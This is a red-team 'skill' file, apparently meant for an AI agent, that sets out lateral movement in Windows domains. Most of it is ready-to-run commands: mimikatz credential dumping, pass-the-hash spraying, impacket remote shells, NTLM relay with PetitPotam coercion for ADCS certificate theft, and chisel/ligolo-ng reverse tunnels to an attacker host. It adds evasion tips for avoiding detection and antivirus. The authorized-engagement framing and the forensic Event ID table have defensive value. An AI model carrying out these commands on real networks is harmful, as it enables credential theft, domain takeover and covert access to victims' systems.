---
name: offensive-lateral-movement
description: 'Moves laterally across Windows and Linux networks during authorized red-team
  engagements. Covers credential-based movement (pass-the-hash with crackmapexec/netexec and
  impacket, pass-the-ticket, overpass-the-hash), NTLM relay attacks (ntlmrelayx with
  PetitPotam/DFSCoerce/PrinterBug coercion, targeting SMB/LDAP/ADCS), remote execution
  protocols (WMI, WinRM/evil-winrm, PsExec, DCOM), RDP session hijacking on terminal
  servers, and network pivoting through tunneling tools (chisel reverse SOCKS, ligolo-ng
  TUN interface, SSH dynamic/local/remote forwarding, double-pivot chaining). Emphasis on
  OPSEC: which technique creates which forensic artifact, what SMB signing/Credential Guard/
  LAPS block, and which Event IDs fire. Use when you hold at least one credential or hash
  and need to reach high-value hosts — domain controllers, databases, file servers —
  across network segments. Activates for pass-the-hash, PtH, pass-the-ticket, NTLM relay,
  ntlmrelayx, PetitPotam, evil-winrm, chisel, ligolo-ng, and RDP hijack.

  '
domain: cybersecurity
subdomain: post-exploitation
tags:
- lateral-movement
- pass-the-hash
- NTLM-relay
- chisel
- ligolo-ng
- evil-winrm
- impacket
- mimikatz
- pivoting
- ATT&CK-T1021
- ATT&CK-T1550
version: 1.0.0
author: 'Kai Aizen (SnailSploit/Claude-Red, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1021
- T1021.002
- T1021.003
- T1021.006
- T1550.002
- T1550.003
- T1557.001
- T1563.002
related_skills:
- offensive-persistence
- offensive-data-exfiltration
- offensive-network-attacks
- exploiting-kerberoasting-with-impacket
---
# Offensive: Lateral Movement

## When to Use

Use this skill when you hold at least one valid credential, NTLM hash, or Kerberos ticket
on a compromised host and need to expand access across the network. The goal is to reach
high-value targets — domain controllers, database servers, file shares, jump boxes — while
leaving the smallest forensic footprint your OPSEC posture requires.

Three main classes of movement, in order of operator preference:

- **Credential reuse** (PtH, PtT, overpass-the-hash) — fastest; spray a recovered hash or
  ticket across reachable hosts.
- **NTLM relay** — no cracked password needed; coerce machine authentication and relay it to
  targets without SMB signing.
- **Remote execution** (WMI, WinRM, PsExec, DCOM) — direct command execution once you have
  valid creds; each leaves a different forensic trail.

When the target network is segmented, layer **pivoting** (chisel, ligolo-ng, SSH tunnels) on
top of any of the above to bridge VLAN or firewall boundaries.

**Authorization:** lateral movement touches hosts beyond the initial foothold. Confirm each
target host is in the written scope, and that your engagement rules permit active exploitation
(not just enumeration) on those hosts.

## Prerequisites

- At least one recovered credential, NTLM hash, or Kerberos ticket.
- `crackmapexec` / `netexec`, `impacket` suite, `evil-winrm`, `mimikatz`.
- For pivoting: `chisel`, `ligolo-ng`, or SSH access to a pivot host.
- For relay: `Responder`, `ntlmrelayx`, and a coercion tool (PetitPotam, DFSCoerce, or
  PrinterBug).

## The Credential-Proof Gate (read first — non-negotiable)

**Moving to a new host is not a finding unless you demonstrate authenticated access or command
execution on that host.** A successful SMB null session or anonymous bind is not lateral
movement — it is enumeration.

**NOT lateral movement:**
- crackmapexec returning `[+]` with `STATUS_LOGON_FAILURE` — that is a failed spray.
- Connecting to a share with anonymous/guest access — no credential reuse involved.
- A port scan showing 445/5985 open — that is reconnaissance.

**IS lateral movement:**
- `crackmapexec smb ... -H <hash> -x "whoami"` returning the target's hostname and user.
- An interactive shell via evil-winrm, wmiexec, or psexec on the new host.
- A relayed NTLM auth producing a SAM dump, shadow credentials, or ADCS certificate.

## Workflow

### Step 1 — Enumerate reachable hosts and harvest credentials
```bash
crackmapexec smb 10.10.10.0/24 --shares         # map SMB hosts and shares
nxc smb 10.10.10.0/24 --gen-relay-list relay_targets.txt   # hosts without SMB signing
```
```powershell
# mimikatz credential dump on current host
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```

### Step 2 — Pass-the-hash (fastest path)
```bash
# Spray the recovered hash across the subnet
crackmapexec smb 10.10.10.0/24 -u administrator -H <NT_HASH> --no-bruteforce

# Interactive shell via impacket (wmiexec = stealthier, no service creation)
impacket-wmiexec -hashes aad3b435b51404ee:<NT_HASH> corp.local/admin@10.10.10.50

# evil-winrm PtH (if WinRM is open on 5985/5986)
evil-winrm -i 10.10.10.50 -u administrator -H <NT_HASH>
```

### Step 3 — Pass-the-ticket / overpass-the-hash
```bash
# Overpass-the-hash: convert NTLM hash to a Kerberos TGT
impacket-getTGT -hashes aad3b435b51404ee:<NT_HASH> corp.local/administrator
export KRB5CCNAME=administrator.ccache

# Use the ticket with any impacket tool
impacket-psexec -k -no-pass corp.local/administrator@dc01.corp.local
```
```powershell
# mimikatz overpass-the-hash — spawns a process with the injected ticket
sekurlsa::pth /user:administrator /domain:corp.local /ntlm:<NT_HASH> /run:powershell.exe
```

### Step 4 — NTLM relay (no cracked password needed)
```bash
# Disable SMB/HTTP in Responder.conf — ntlmrelayx handles those protocols
impacket-ntlmrelayx -tf relay_targets.txt -smb2support   # SAM dump by default

# Coerce authentication from a DC
python3 PetitPotam.py <LISTENER_IP> <TARGET_DC_IP>
python3 dfscoerce.py -u user -p password -d corp.local <LISTENER_IP> <TARGET_DC_IP>

# Relay to ADCS for certificate theft (ESC8)
impacket-ntlmrelayx -t http://ca.corp.local/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# Relay to LDAP for shadow credentials or delegation abuse
impacket-ntlmrelayx -t ldaps://dc01.corp.local --shadow-credentials --shadow-target ws01$
```

### Step 5 — Remote execution alternatives
```bash
# WMI — no service creation; output via temp file on ADMIN$
impacket-wmiexec corp.local/admin:Password1@10.10.10.50

# PsExec — creates a service; noisier but reliable
impacket-psexec corp.local/admin:Password1@10.10.10.50

# smbexec — no binary upload, cmd.exe-based service
impacket-smbexec corp.local/admin:Password1@10.10.10.50

# DCOM — MMC20.Application object for remote code execution
impacket-dcomexec -object MMC20 corp.local/admin:Password1@10.10.10.50
```

### Step 6 — Network pivoting (segmented networks)
```bash
# chisel — reverse SOCKS through one binary
chisel server --reverse --port 8080                       # attack box
chisel client <ATTACK_IP>:8080 R:socks                    # pivot host
proxychains impacket-wmiexec corp.local/admin:Pass@10.10.20.50

# ligolo-ng — TUN interface, no proxychains needed
ligolo-proxy -selfcert -laddr 0.0.0.0:11601              # attack box
ligolo-agent -connect <ATTACK_IP>:11601 -ignore-cert      # pivot host
# In ligolo console: session → start → add route on attack box
sudo ip route add 10.10.20.0/24 dev ligolo

# SSH dynamic SOCKS proxy
ssh -D 1080 user@pivot-host
proxychains crackmapexec smb 10.10.20.0/24
```

## Execution Method Forensic Reference

| Method | Event IDs / Artifacts | OPSEC cost |
|--------|----------------------|------------|
| PsExec | 7045 (service created), 5145 (ADMIN$ share), binary on disk | High |
| WMI | WMI-Activity/Operational, 4688 (process creation), temp file on ADMIN$ | Medium |
| WinRM | WinRM/Operational, PowerShell/Operational, 4624 type 3 | Medium |
| DCOM | 10016 (DistributedCOM), 4688, RPC traffic on 135 + dynamic ports | Medium |
| evil-winrm | Same as WinRM + Ruby User-Agent in HTTP headers | Medium |
| NTLM relay | 4624 type 3 from unexpected source, ntlmrelayx process on attacker host | Low (on target) |
| RDP hijack | 4778/4779 (session reconnect/disconnect) | Low (SYSTEM context) |

## Validation Gate (before reporting)

1. **What did you actually achieve on the new host?** Show the whoami output, recovered data,
   or planted persistence. A connection attempt is not access.
2. **What does the victim lose?** Domain admin compromise, database access, sensitive file
   share read — state the concrete impact.
3. **Reproducible from scratch in scope?** Document the credential source, the movement
   technique, and the target host. A second operator can follow the steps and reach the
   same host.

## Key Concepts

| Term | Definition |
|------|-----------|
| **Pass-the-hash** | Authenticating with an NTLM hash without knowing the plaintext password |
| **Overpass-the-hash** | Converting an NTLM hash into a Kerberos TGT for Kerberos-based access |
| **NTLM relay** | Forwarding captured NTLM authentication to a target service the victim can access |
| **SMB signing** | Cryptographic signing of SMB packets; when required, it blocks relay attacks |
| **Credential Guard** | Windows virtualization-based protection that prevents LSASS hash extraction |
| **LAPS** | Local Administrator Password Solution; randomizes local admin passwords per host |

## Tools & Systems

- **crackmapexec / netexec** — credential spraying, share enumeration, relay-list generation
- **impacket** — wmiexec, psexec, smbexec, dcomexec, ntlmrelayx, getTGT, getST
- **evil-winrm** — WinRM shell with PtH, file transfer, and PowerShell integration
- **mimikatz** — credential extraction, ticket injection, overpass-the-hash
- **chisel** — HTTP/HTTPS tunnel with reverse SOCKS for pivoting
- **ligolo-ng** — TUN-based pivot creating a direct IP route to the target network
- **PetitPotam / DFSCoerce / PrinterBug** — NTLM authentication coercion tools

## Common Pitfalls

- **Spraying without --no-bruteforce.** Testing multiple users x multiple passwords triggers
  account lockout policies and generates a wave of 4771/4625 events.
- **Using PsExec when stealth matters.** It creates a service (Event 7045) and drops a binary
  on ADMIN$ — prefer wmiexec or WinRM.
- **Ignoring SMB signing before relay.** If SMB signing is required, relay silently fails.
  Always generate and check the relay list first.
- **Forgetting Credential Guard.** On modern Windows with VBS enabled, sekurlsa::logonpasswords
  returns empty. You need an alternative credential source (NTDS.dit, LSASS minidump via
  comsvcs.dll, or Kerberos ticket extraction).
- **Running ligolo-agent without checking AV.** The binary is signatured. Use chisel (less
  detected) or compile from source with name/hash randomization.

## Related Skills & Chains

- **offensive-persistence** — plant persistence on the new host before moving further;
  lateral movement without persistence is access that evaporates on reboot.
- **offensive-data-exfiltration** — once you reach the target data, exfil it through a covert
  channel documented in the exfil skill.
- **offensive-network-attacks** — LLMNR/NBT-NS poisoning with Responder feeds captured
  NTLMv2 hashes directly into relay or cracking workflows.
- **exploiting-kerberoasting-with-impacket** — Kerberoasting recovers service account
  passwords that enable further lateral movement.

---
*Adapted under MIT from Claude-Red (github.com/SnailSploit/Claude-Red, author Kai Aizen /
SnailSploit), re-authored into Hannibal's skill format. Techniques synthesized from public
research on pass-the-hash (Hummel, 2017), NTLM relay (Dirk-jan Mollema), and MITRE ATT&CK
Lateral Movement tactic (TA0008).*
